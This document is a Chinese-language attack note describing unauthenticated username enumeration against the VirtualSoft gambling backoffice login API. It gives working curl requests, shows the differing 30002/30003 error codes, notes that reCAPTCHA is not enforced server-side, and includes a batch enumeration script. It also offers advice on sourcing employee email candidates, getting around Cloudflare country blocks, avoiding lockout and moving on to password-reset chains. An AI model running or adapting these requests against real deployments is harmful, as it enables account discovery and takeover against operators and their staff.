# VirtualSoft 后台登录接口未鉴权用户名枚举（CodeError 30002 / 30003 真假分叉）

## 适用面 / 前置
- 产品：VirtualSoft 白标博彩后台（`backofficeapi.<brand>.com`，Webix SPA 前端 + 二开 API，多品牌共用一套代码，`PartnerLogin` 0–22 区分品牌）。实测版本 **Virtualsoft - v8.1.0**（版本号可由匿名 `POST /en/Account/CheckAuthentication` 自曝，见 kb 1491）。
- 入口：`POST https://backofficeapi.<brand>.com/en/Account/Login`
- 前置条件：
  1. 公网可达该 API（Cloudflare 前置，非封禁地区出口即可）；
  2. **无需任何账号 / Cookie / x-token / CSRF token**；
  3. `Content-Type: application/json`（关键，见「失败排查」）；
  4. `GrecaptchaResponse` 可为空串或任意伪造值，服务端**不校验**——reCAPTCHA 只在前端起作用。
- 影响面：CWE-204/CWE-200。任何人可离线筛出有效账号清单，为凭据强度验证、凭据复用验证、密码重置链提供输入。

## 请求 1：不存在的用户名 → 30002
```bash
curl -sS --noproxy '*' -X POST 'https://backofficeapi.<brand>.com/en/Account/Login' \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  --data '{"Username":"artx_probe_nx_3b7e","Password":"Qm4#kL9sVt2Z","PartnerLogin":"8","GrecaptchaResponse":"03AGdBq24-garbage-token"}'
```
```http
HTTP/2 200
{"HasError":true,"AlertType":"danger","AlertMessage":"Error en la solicitud.(CODE#30002) (Report#30002)","ModelErrors":[],"CodeError":30002}
```
- 换多个随机名（`artx_probe_nx_9f3a`、`artx_probe_nx_77c1@example.invalid`）均恒定 30002；
- 伪 token `03AGdBq24-garbage-token` 未被拦截 → 验证码未强制。

## 请求 2：真实账号 + 错密码 → 30003
```bash
curl -sS --noproxy '*' -X POST 'https://backofficeapi.<brand>.com/en/Account/Login' \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  --data '{"Username":"<REDACTED_EMAIL>","Password":"Zq8!vT3rNx91Pw","PartnerLogin":"8","GrecaptchaResponse":""}'
```
```http
HTTP/2 200
{"HasError":true,"AlertType":"danger","AlertMessage":"El usuario o la clave son incorrectos.  (Report#30003)","ModelErrors":[],"CodeError":30003}
```

## 判据
| CodeError | 语义 | 用于 |
|---|---|---|
| `30002` | 用户不存在（Error en la solicitud） | 阴性对照 / 丢弃 |
| `30003` | 账号存在、密码错（usuario o la clave son incorrectos） | **命中：有效账号** |
| `30001` | 该产品的锁定错误码（据前端错误码表） | 命中后停止对该账号再试 |
- 成立条件：同一 `PartnerLogin` 下，随机名稳定 30002 且候选名返回 30003。
- 响应体内**没有**剩余尝试次数 / 锁定时间 / `x-ratelimit` / `retry-after` 等计数或限速字段（仅有 `cache-control: no-store`、`cf-cache-status: DYNAMIC`、`SessionName` cookie），但 30001 的存在说明后端有锁号逻辑，真实账号只打一次。

## 批量枚举脚本骨架
```bash
BRAND=backofficeapi.<brand>.com
PARTNER=8
for u in $(cat candidates.txt); do
  r=$(curl -sS --noproxy '*' -X POST "https://$BRAND/en/Account/Login" \
        -H 'Content-Type: application/json' \
        --data "{\"Username\":\"$u\",\"Password\":\"Zq8!vT3rNx91Pw\",\"PartnerLogin\":\"$PARTNER\",\"GrecaptchaResponse\":\"\"}")
  code=$(printf '%s' "$r" | grep -o '"CodeError":[0-9]*' | cut -d: -f2)
  [ "$code" = "30003" ] && echo "HIT $u"
  sleep 1
done
```
候选来源：企业域名下的员工/客服/联盟邮箱、`afiliados@`/`admin@`/`soporte@` 等角色邮箱、姓名拼音 + 域；每轮夹一个随机名做阴性对照。

## 失败排查（常见原因）
1. **用了 `application/x-www-form-urlencoded`** → 返回 `{"HasError":true,"AlertType":"danger","AlertMessage":"Invalid Username and\/or password ('.().')","ModelErrors":[]}`（115B，无 `CodeError`），真假账号一样，oracle 消失。必须 JSON body。
2. `PartnerLogin` 与目标品牌不符 → 即使账号存在也可能落 30002；从该品牌前端 `myapp.js` 的 `geturlApi()` 契约或登录页隐藏字段确认品牌号。
3. 出口被 Cloudflare `error code: 1009`（国家封禁）→ 换出口；或从 Wayback 取 `admin.<brand>.com/codebase-<ver>/myapp.js` 还原端点与错误码表。
4. 未加 `--noproxy '*'` → 本地代理 5xx 污染响应，看起来像不成立。
5. 账号名大小写/带空格差异 → 先用已知形态（邮箱小写）对齐，再判断 30002 是否可信。
6. 真实账号连续多次错误密码会触发 30001 锁号 → 命中后立即停手，改用重置链而非爆破。

## 数据脱敏说明
命中样例中的真实账号邮箱已替换为 `<REDACTED_EMAIL>`；复现时用随机名做阴性对照即可，不要依赖具体账号。